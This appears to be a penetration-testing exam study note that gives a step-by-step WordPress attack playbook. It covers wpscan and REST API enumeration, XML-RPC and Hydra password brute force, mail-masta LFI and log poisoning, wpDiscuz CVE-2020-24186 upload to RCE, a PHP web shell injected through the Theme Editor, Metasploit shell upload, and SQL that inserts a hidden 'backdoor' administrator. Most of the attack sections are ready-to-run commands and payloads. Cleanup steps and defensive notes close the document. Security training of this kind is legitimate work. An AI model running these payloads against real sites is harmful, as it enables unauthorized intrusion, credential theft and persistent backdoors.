# 18 — Application Attacks (WordPress)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

> [!TLDR]
> **WHEN:** Target is identified as a WordPress CMS.
>
> **FLOW:** ENUMERATE (`wpscan`) → BRUTE FORCE / EXPLOIT PLUGIN → THEME EDITOR / UPLOAD SHELL → RCE
>
> **PRIMARY CHECKS:** `wpscan`, `xmlrpc.php`, `/wp-json/wp/v2/users`, Theme Editor, Plugin CVEs
>
> **GOAL:** Gain administrative access to the WordPress backend to achieve Remote Code Execution (RCE) via theme manipulation, plugin exploitation, or database manipulation.

---

## 🎯 OBJECTIVE

Exploit the WordPress ecosystem, which consists of the core software, themes, and over 50,000 plugins. Since the majority of WordPress vulnerabilities originate from third-party plugins, systematic enumeration is critical. Once administrative access is obtained (via brute-forcing or plugin exploits), leverage the Theme Editor or Metasploit to deploy web shells and achieve RCE.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive WordPress Enumeration (Requires WPVulnDB API token for CVE mapping)
wpscan --url http://target.com --enumerate u,ap,at --api-token <TOKEN>

# Aggressive Plugin Detection
wpscan --url http://target.com --enumerate ap --plugins-detection aggressive
```

## Manual

### Fingerprinting & User Enumeration

```bash
# Check for WordPress indicators
curl -s http://target.com/robots.txt
curl -s http://target.com/readme.html | grep -i version

# REST API User Enumeration (Often exposed by default)
curl -s http://target.com/wp-json/wp/v2/users | jq '.[].slug'

# Author ID Enumeration
for i in {1..10}; do curl -s -o /dev/null -w "%{http_code}\n" "http://target.com/?author=$i"; done

# XML-RPC Availability (Used for brute-forcing and DDoS)
curl -X POST http://target.com/xmlrpc.php -d "<?xml version=\"1.0\"?><methodCall><methodName>system.listMethods</methodName></methodCall>"
```

> [!CHECK]  
> **Look for:**
> - Exposed `/wp-content/plugins/` directory listings.
> - Version numbers in `<meta name="generator" content="WordPress X.X" />`.
> - Valid usernames confirmed via `/wp-login.php` error messages ("The password for user X is incorrect" vs "Unknown user").

---

# 🧭 02 — DECISION TREE

```text
                     WORDPRESS IDENTIFIED
                          │
                          ▼
                 Enumerate Users & Plugins
                 (wpscan / REST API / Source)
                          │
                          ▼
                 Vulnerable Plugin Found?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Exploit CVE     Brute Force Credentials
              (e.g., LFI/RCE) (XML-RPC or wp-login)
                    │           │
                    ▼           ▼
              RCE Achieved?   Admin Creds Found?
                    │           │
                   YES         YES
                    │           │
                    ▼           ▼
              Cleanup &      Access wp-admin Dashboard
              Pivot               │
                                  ▼
                         Code Execution Vector?
                            │           │
                      ┌─────┴─────┐     │
                      ▼           ▼     ▼
                 Theme Editor  Metasploit  DB Access
                 (Inject PHP)  (Upload)   (Insert Admin)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Authentication Brute Force (XML-RPC)

> [!WHEN]  
> You have enumerated valid usernames, and `xmlrpc.php` is accessible. XML-RPC allows sending multiple login attempts in a single HTTP request, bypassing standard rate limits.

### EXPLOIT
```bash
# WPScan XML-RPC Brute Force
wpscan --url http://target.com \
       --password-attack xmlrpc \
       -t 20 \
       -U admin,john \
       -P /usr/share/wordlists/rockyou.txt

# Alternative: Hydra
hydra -l john -P rockyou.txt target.com http-post-form \
      "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:The password for"
```

---

## Attack Vector 2 — Plugin Exploitation

> [!WHEN]  
> Enumeration reveals outdated or vulnerable plugins.

### EXPLOIT (mail-masta LFI)
```bash
# Unauthenticated Local File Inclusion
curl -s "http://target.com/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd"

# Read WP Config for DB Credentials
curl -s "http://target.com/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=../../../wp-config.php"

# Log Poisoning via LFI (Combine with User-Agent injection)
curl -H "User-Agent: <?php system(\$_GET['cmd']); ?>" "http://target.com/"
curl -s "http://target.com/wp-content/plugins/mail-masta/.../count_of_send.php?pl=/var/log/apache2/access.log&cmd=id"
```

### EXPLOIT (wpDiscuz RCE - CVE-2020-24186)
```bash
# Automated Unauthenticated File Upload to RCE
python3 wp_discuz.py -u http://target.com -p "/?p=1"

# Access the uploaded web shell (Note: Output includes GIF header bypass)
curl -s "http://target.com/wp-content/uploads/2021/08/[WEBSHELL].php?cmd=id"
```

---

## Attack Vector 3 — Theme Editor Web Shell (Admin Access)

> [!WHEN]  
> You have valid `Administrator` credentials and can access the `wp-admin` dashboard.

### EXPLOIT
1. Navigate to **Appearance → Theme Editor**.
2. Select an **inactive theme** (e.g., `Twenty Nineteen`) to avoid breaking the live site.
3. Select a template file like `404.php` or `footer.php`.
4. Inject PHP code at the top of the file:
   ```php
   <?php if(isset($_GET['cmd'])) { echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>"; } ?>
   ```
5. Click **Update File**.

### EXECUTE
```bash
curl "http://target.com/wp-content/themes/twentynineteen/404.php?cmd=id"
```

---

## Attack Vector 4 — Metasploit Automation

> [!WHEN]  
> You have admin credentials and want a quick, stable Meterpreter shell.

### EXPLOIT
```text
msf6 > use exploit/unix/webapp/wp_admin_shell_upload
msf6 exploit(wp_admin_shell_upload) > set USERNAME john
msf6 exploit(wp_admin_shell_upload) > set PASSWORD firebird1
msf6 exploit(wp_admin_shell_upload) > set RHOSTS 172.16.5.25
msf6 exploit(wp_admin_shell_upload) > set VHOST target.com
msf6 exploit(wp_admin_shell_upload) > set LHOST 172.16.5.200
msf6 exploit(wp_admin_shell_upload) > exploit
```

---

## Attack Vector 5 — Database Manipulation (Backdoor Admin)

> [!WHEN]  
> You have database access (e.g., via SQLi or extracted `wp-config.php` credentials) but cannot log into the web UI.

### EXPLOIT
```sql
-- Connect to the WordPress database
mysql -h localhost -u db_user -p database_name

-- Insert a new admin user (Password is MD5 hashed)
INSERT INTO wp_users (user_login, user_pass, user_email, user_status, display_name) 
VALUES ('backdoor', MD5('password123'), 'admin@site.com', 0, 'Backdoor Admin');

-- Grant Administrator capabilities
INSERT INTO wp_usermeta (user_id, meta_key, meta_value) 
VALUES (LAST_INSERT_ID(), 'wp_capabilities', 'a:1:{s:13:"administrator";b:1;}');
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify RCE via Theme Editor or Plugin Upload
curl -s "http://target.com/wp-content/themes/twentynineteen/404.php?cmd=whoami"
# Expected: www-data

# Verify DB Backdoor
# Log into wp-login.php with backdoor:password123 and verify admin dashboard access.
```

> [!SUCCESS]  
> Commands execute as the web server user (`www-data`), or administrative dashboard access is confirmed.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> WordPress artifacts are highly visible to site administrators and automated integrity checkers.

### Action
```bash
# 1. Revert modified theme files via wp-admin or DB
# 2. Delete uploaded web shells
rm /var/www/html/wp-content/uploads/2021/08/[WEBSHELL].php

# 3. Remove backdoor database users
mysql -e "DELETE FROM wp_users WHERE user_login='backdoor'; DELETE FROM wp_usermeta WHERE meta_value LIKE '%backdoor%';"

# 4. Clear WordPress cache (if caching plugins are active)
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WORDPRESS ATTACK CHAIN
│
├── Enumerate: wpscan (users, plugins, themes) + REST API
├── Attack Surface:
│      ├── Vuln Plugin? → Exploit CVE (mail-masta LFI, wpDiscuz RCE)
│      └── Weak Creds? → Brute Force via xmlrpc.php
│
├── Admin Access Achieved:
│      ├── Theme Editor → Inject PHP into 404.php
│      ├── Metasploit → wp_admin_shell_upload
│      └── DB Access → INSERT new admin user
│
└── RCE / Persistence → Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Enumerate Users | `curl -s target.com/wp-json/wp/v2/users \| jq '.[].slug'` |
| WPScan Full Enum | `wpscan --url <URL> --enumerate u,ap,at --api-token <TOKEN>` |
| XML-RPC Brute Force | `wpscan --url <URL> --password-attack xmlrpc -U user -P wordlist.txt` |
| Plugin LFI | `?pl=../../../../etc/passwd` (mail-masta) |
| Theme Shell | `<?php system($_GET['cmd']); ?>` in `404.php` |
| DB Backdoor | `INSERT INTO wp_users ... MD5('pass') ...` |
| Metasploit Module | `exploit/unix/webapp/wp_admin_shell_upload` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| XML-RPC Brute Force | High volume of POST requests to `xmlrpc.php` | Disable XML-RPC if not needed (`add_filter('xmlrpc_enabled', '__return_false');`) |
| Plugin Exploitation | Outdated plugin versions; WAF alerts on LFI/RCE payloads | Auto-update plugins; Remove unused plugins; Deploy WAF |
| Theme Editor Abuse | File modification timestamps; Web shell signatures | Disable file editing in `wp-config.php`: `define('DISALLOW_FILE_EDIT', true);` |
| DB Manipulation | Unexpected new users in `wp_users` | Restrict DB access; Monitor for new admin role assignments |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **WordPress is only as secure as its weakest plugin.** The core software is heavily audited, but the ecosystem relies on thousands of third-party developers. Always prioritize plugin enumeration and CVE research. If you gain admin access, the Theme Editor is the fastest path to RCE, but remember to disable file editing (`DISALLOW_FILE_EDIT`) in your remediation report.

> [!TLDR]  
> **1. Enumerate (wpscan) → 2. Brute Force (xmlrpc) OR Exploit Plugin → 3. Access wp-admin → 4. Theme Editor / Metasploit → 5. RCE → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

